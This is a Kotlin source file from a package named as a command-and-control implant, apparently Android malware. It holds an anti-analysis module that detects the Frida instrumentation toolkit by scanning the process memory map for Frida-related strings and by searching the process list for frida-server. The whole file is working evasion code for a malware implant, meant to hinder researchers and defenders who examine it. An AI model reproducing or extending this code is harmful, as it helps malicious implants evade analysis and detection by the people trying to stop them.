package com.c2.implant.anti

import java.io.File

object AntiFrida {
    fun detect(): Boolean = checkMaps() || checkProcesses()

    private fun checkMaps(): Boolean {
        val f = File("/proc/self/maps")
        if (!f.exists()) return false
        return try {
            val needles = listOf("frida", "gum-js-loop", "gadget", "linjector")
            val content = f.readText().lowercase()
            needles.any { content.contains(it) }
        } catch (_: Throwable) { false }
    }

    private fun checkProcesses(): Boolean {
        return try {
            val proc = Runtime.getRuntime().exec(arrayOf("ps", "-A"))
            val output = proc.inputStream.bufferedReader().readText()
            try { proc.destroy() } catch (_: Throwable) {}
            output.lowercase().contains("frida-server")
        } catch (_: Throwable) { false }
    }
}